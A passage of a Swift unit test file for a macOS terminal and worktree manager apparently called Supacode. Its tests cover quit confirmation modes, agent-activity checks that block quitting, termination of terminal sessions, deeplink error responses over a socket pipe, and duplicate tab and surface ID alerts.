      SettingsRepositorySummary(id: $0.id.rawValue, name: $0.name, rootURL: $0.rootURL)
    }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositories,
        settings: settings
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, _ in true }
    }
    store.exhaustivity = .off
    return store
  }

  private func makeConfirmationState(
    worktreeID: Worktree.ID, input: String
  ) -> DeeplinkInputConfirmationFeature.State {
    DeeplinkInputConfirmationFeature.State(
      worktreeID: worktreeID, question: .command(input), action: .tabNew(input: input, id: nil))
  }

  // MARK: - Quit.

  // `.requestQuit` always terminates immediately now that zmx persists surfaces across quit.
  // Tests MUST inject an `AppLifecycleClient.terminate` override; otherwise the live client
  // kills the test process via `NSApplication.shared.terminate(nil)`.

  @Test(.dependencies) func requestQuitTerminates() async {
    let worktree = makeWorktree()
    let terminated = LockIsolated(false)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = { terminated.setValue(true) }
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(terminated.value)
    #expect(store.state.quitQuestion == nil)
  }

  @Test(.dependencies) func requestQuitWithAlwaysModeShowsAlert() async {
    let worktree = makeWorktree()
    var settings = GlobalSettings.default
    settings.confirmQuitMode = .always
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(settings: settings),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(store.state.quitQuestion != nil)
  }

  @Test(.dependencies) func requestQuitInAutoModeWithBlockingScriptShowsAlert() async {
    let worktree = makeWorktree()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.hasInflightBlockingScripts = { true }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(store.state.quitQuestion != nil)
  }

  @Test(.dependencies, arguments: [AgentPresenceFeature.Activity.awaitingInput, .idle])
  func requestQuitAsksForAnAgentMarkedAsRead(activity: AgentPresenceFeature.Activity) async {
    let worktree = makeWorktree()
    let surface = UUID()
    var record = AgentPresenceFeature.PresenceRecord(activity: activity, pids: [42])
    _ = record.markRead([.waiting])
    var presence = AgentPresenceFeature.State()
    presence.bySurface[surface] = [.claude]
    presence.records[.init(agent: .claude, surfaceID: surface)] = record
    var repositories = makeRepositoriesState(worktree: worktree)
    repositories.reconcileSidebarForTesting()
    repositories.sidebarItems[id: worktree.id]?.agentSnapshot = presence.rowSnapshot(across: [surface])
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositories, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = {}
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect((store.state.quitQuestion != nil) == (activity == .awaitingInput))
  }

  @Test(.dependencies) func confirmQuitAndTerminateInvokesTerminateAllSessions() async {
    let worktree = makeWorktree()
    let terminated = LockIsolated(false)
    let terminateSessionsCalled = LockIsolated(false)
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.quitQuestion = QuitQuestion(.quit, in: initialState, hasScripts: false, hasZmx: true)
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = { terminated.setValue(true) }
      $0.terminalClient.hasInflightBlockingScripts = { false }
      $0.terminalClient.terminateAllSessions = { terminateSessionsCalled.setValue(true) }
    }
    store.exhaustivity = .off

    await store.send(.quitQuestion(.presented(.quitAndStopAll)))
    await store.finish()

    #expect(terminateSessionsCalled.value)
    #expect(terminated.value)
    #expect(store.state.quitQuestion == nil)
  }

  @Test(.dependencies) func dialogDismissDrainsPendingResponseFD() async {
    let worktree = makeWorktree()
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("echo hello"),
      action: .tabNew(input: "echo hello", id: nil),
      responseFD: writeFD,
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    }
    store.exhaustivity = .off

    await store.send(.deeplinkInputConfirmation(.dismiss))
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
  }

  @Test(.dependencies) func cancelQuitAlertPreservesPendingResponseFD() async {
    // Regression guard for the deleted pre-three-button-alert test: dismissing
    // the quit confirmation must NOT drain a pending CLI socket response FD.
    // Only an answer that quits should trigger the drain.
    let worktree = makeWorktree()
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }
    var settings = GlobalSettings.default
    settings.confirmQuitMode = .always
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(settings: settings),
    )
    initialState.deeplinkInputConfirmation = DeeplinkInputConfirmationFeature.State(
      worktreeID: worktree.id,
      question: .command("echo hello"),
      action: .tabNew(input: "echo hello", id: nil),
      responseFD: writeFD,
    )
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    #expect(store.state.quitQuestion != nil)
    let priorFD = store.state.deeplinkInputConfirmation?.responseFD
    await store.send(.quitQuestion(.dismiss))

    #expect(store.state.quitQuestion == nil)
    // Critical: the FD must still be live on the confirmation state, NOT drained.
    #expect(store.state.deeplinkInputConfirmation?.responseFD == priorFD)
    // No JSON should have been written by the dismiss; the FD stays open for
    // the eventual deeplink confirmation to drain.
    _ = writeFD
  }

  @Test(.dependencies) func requestQuitInNeverModeSkipsAlertEvenWithActiveWork() async {
    // `.never` short-circuits before `hasActiveWorkBlockingQuit` runs.
    let worktree = makeWorktree()
    let terminated = LockIsolated(false)
    var settings = GlobalSettings.default
    settings.confirmQuitMode = .never
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(settings: settings),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = { terminated.setValue(true) }
      // Active work, but `.never` shouldn't even consult it.
      $0.terminalClient.hasInflightBlockingScripts = { true }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(store.state.quitQuestion == nil)
    #expect(terminated.value)
  }

  @Test(.dependencies, arguments: [AgentPresenceFeature.Activity.busy, .compacting, .awaitingInput, .error])
  func requestQuitInAutoModeWithBusyAgentShowsAlert(activity: AgentPresenceFeature.Activity) async {
    let worktree = makeWorktree()
    let surface = UUID()
    var presence = AgentPresenceFeature.State()
    presence.bySurface[surface] = [.claude]
    presence.records[.init(agent: .claude, surfaceID: surface)] = .init(activity: activity, pids: [42])
    var repositoriesState = makeRepositoriesState(worktree: worktree)
    repositoriesState.reconcileSidebarForTesting()
    repositoriesState.sidebarItems[id: worktree.id]?.agentSnapshot = presence.rowSnapshot(across: [surface])
    let terminated = LockIsolated(false)
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositoriesState,
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = { terminated.setValue(true) }
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(store.state.quitQuestion != nil)
    #expect(!terminated.value)
  }

  @Test(.dependencies) func requestQuitInAutoModeWithPendingLifecycleShowsAlert() async {
    let worktree = makeWorktree()
    var repositoriesState = makeRepositoriesState(worktree: worktree)
    repositoriesState.reconcileSidebarForTesting()
    repositoriesState.sidebarItems[id: worktree.id]?.lifecycle = .pending
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: repositoriesState,
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    await store.send(.requestQuit)
    await store.finish()

    #expect(store.state.quitQuestion != nil)
  }

  @Test(.dependencies) func failedCreationDoesNotHoldUpQuitting() async {
    let worktree = makeWorktree()
    var repositoriesState = makeRepositoriesState(worktree: worktree)
    var failed = PendingWorktree(
      id: "pending:1", repositoryID: repositoriesState.repositories[0].id,
      progress: WorktreeCreationProgress(stage: .creatingWorktree, worktreeName: "feature/x"))
    failed.failure = RowFailure(title: "boom", since: Date(timeIntervalSince1970: 0))
    repositoriesState.pendingWorktrees = [failed]
    repositoriesState.reconcileSidebarForTesting()
    let store = TestStore(
      initialState: AppFeature.State(repositories: repositoriesState, settings: SettingsFeature.State())
    ) {
      AppFeature()
    } withDependencies: {
      $0.appLifecycleClient.terminate = {}
      $0.terminalClient.hasInflightBlockingScripts = { false }
    }
    store.exhaustivity = .off

    #expect(store.state.repositories.sidebarItems[id: failed.id]?.activity.status == .failed)
    await store.send(.requestQuit)
    await store.finish()
    #expect(store.state.quitQuestion == nil)
  }

  @Test(.dependencies) func terminateAllTerminalSessionsClosesEveryTabAndNothingElse() async {
    let worktree = makeWorktree()
    let selected = Self.splitLayout(worktreeID: worktree.id)
    // Restored from disk, never opened since launch.
    let unopened = Self.splitLayout(worktreeID: WorktreeID("/tmp/repo/unopened"))
    let contentIDs = Set([selected, unopened].flatMap(\.layout.allContentIDs))
    var initialState = AppFeature.State(
      repositories: makeRepositoriesState(worktree: worktree),
      settings: SettingsFeature.State(),
    )
    initialState.terminals.layouts = [selected, unopened]
    initialState.terminals.selectedWorktreeID = worktree.id
    let repositories = initialState.repositories.repositories
    let killed = LockIsolated<Set<ContentID>>([])
    let spared = LockIsolated<Set<UUID>?>(nil)
    let store = TestStore(initialState: initialState) {
      AppFeature()
    } withDependencies: {
      $0.contentRuntime = ContentRuntime()
      $0.continuousClock = TestClock()
      $0[ContentSessionKiller.self] = ContentSessionKiller { contentID, _ in
        killed.withValue { _ = $0.insert(contentID) }
      }
      $0.terminalClient.hasInflightBlockingScripts = { false }
      $0.terminalClient.reapOrphanSessions = { spared.setValue($0) }
    }
    store.exhaustivity = .off

    await store.send(.requestTerminateAllTerminalSessions)
    #expect(store.state.quitQuestion != nil)
    #expect(store.state.terminals.layouts.allSatisfy { !$0.layout.panes.isEmpty })

    await store.send(.quitQuestion(.presented(.stopAll)))
    await store.finish()
    await store.skipReceivedActions()

    #expect(store.state.quitQuestion == nil)
    // No tab is left to show "Restoring", and none is waking up again.
    #expect(store.state.terminals.layouts.count == 2)
    #expect(store.state.terminals.layouts.allSatisfy { $0.layout.panes.isEmpty && $0.wakingTabs.isEmpty })
    #expect(killed.value == contentIDs)
    // The sweep must not race the closes for the sessions they already kill.
    #expect(spared.value == Set(contentIDs.map(\.rawValue)))
    #expect(store.state.repositories.repositories == repositories)
  }

  /// Two panes side by side, the first with two tabs.
  static func splitLayout(worktreeID: Worktree.ID) -> LayoutFeature.State {
    func pane(tabs count: Int) -> Pane {
      let tabs = (0..<count).map { index in
        TabItem(
          id: TabID(),
          title: "Tab \(index)",
          content: ContentSnapshot(
            id: ContentID(), state: .terminal(TerminalContentState(workingDirectory: nil)))
        )
      }
      return Pane(id: PaneID(), tabs: IdentifiedArray(uniqueElements: tabs), selectedTabID: tabs.first?.id)
    }
    let first = pane(tabs: 2)
    let second = pane(tabs: 1)
    let tree = SplitTree(
      root: .split(
        .init(direction: .horizontal, ratio: 0.5, left: .leaf(view: first.id), right: .leaf(view: second.id))))
    return LayoutFeature.State(
      id: worktreeID,
      layout: PaneLayout(tree: tree, panes: [first, second], focusedPaneID: first.id)
    )
  }

  // MARK: - Invalid socket deeplink sends FD error response.

  @Test(.dependencies) func socketDeeplinkWithInvalidURLSendsErrorResponse() async {
    let worktree = makeWorktree()
    let (readFD, writeFD) = makePipe()
    defer { close(readFD) }
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State()
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0[DeeplinkClient.self].parse = { _ in nil }
    }
    store.exhaustivity = .off

    await store.send(.deeplinkReceived(URL(string: "supacode://bad")!, source: .socket, responseFD: writeFD))
    await store.finish()

    let response = readPipeJSON(readFD)
    #expect(response?["ok"] as? Bool == false)
    #expect((response?["error"] as? String)?.contains("Invalid deeplink") == true)
  }

  // MARK: - Duplicate ID rejection.

  @Test(.dependencies) func tabNewWithDuplicateExplicitIDShowsAlert() async {
    let worktree = makeWorktree()
    let existingTabID = UUID()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, tabID in tabID.rawValue == existingTabID }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(.worktree(id: worktree.id, action: .tabNew(input: nil, id: existingTabID))))
    #expect(!store.state.repositories.messages.isEmpty)
  }

  @Test(.dependencies) func surfaceSplitWithDuplicateExplicitIDShowsAlert() async {
    let worktree = makeWorktree()
    let tabUUID = UUID()
    let surfaceUUID = UUID()
    let existingSurfaceID = UUID()
    let store = TestStore(
      initialState: AppFeature.State(
        repositories: makeRepositoriesState(worktree: worktree),
        settings: SettingsFeature.State(),
      )
    ) {
      AppFeature()
    } withDependencies: {
      $0.terminalClient.tabExists = { _, _ in true }
      $0.terminalClient.surfaceExists = { _, _, _ in true }
      $0.terminalClient.surfaceExistsInWorktree = { _, sID in sID == existingSurfaceID }
    }
    store.exhaustivity = .off

    await store.send(
      .deeplink(
        .worktree(
          id: worktree.id,
          action: .surfaceSplit(
            tabID: tabUUID, surfaceID: surfaceUUID, direction: .horizontal,
            input: nil, id: existingSurfaceID))))
    #expect(!store.state.repositories.messages.isEmpty)
    #expect(store.state.deeplinkInputConfirmation == nil)
  }

  // MARK: - Pipe helpers for responseFD testing.

  private func makePipe() -> (readFD: Int32, writeFD: Int32) {
    var fds: [Int32] = [0, 0]
    let result = fds.withUnsafeMutableBufferPointer { buf in
      Darwin.pipe(buf.baseAddress!)
    }
    precondition(result == 0, "pipe() failed")
    return (fds[0], fds[1])
  }

  private func readPipeJSON(_ fileDescriptor: Int32) -> [String: Any]? {
    var data = Data()
    var buffer = [UInt8](repeating: 0, count: 4096)
    while true {
      let bytesRead = buffer.withUnsafeMutableBufferPointer { buf in
        Darwin.read(fileDescriptor, buf.baseAddress!, buf.count)
      }
      guard bytesRead > 0 else { break }
      data.append(contentsOf: buffer.prefix(bytesRead))
    }
    guard !data.isEmpty else { return nil }
    return try? JSONSerialization.jsonObject(with: data) as? [String: Any]
  }
}
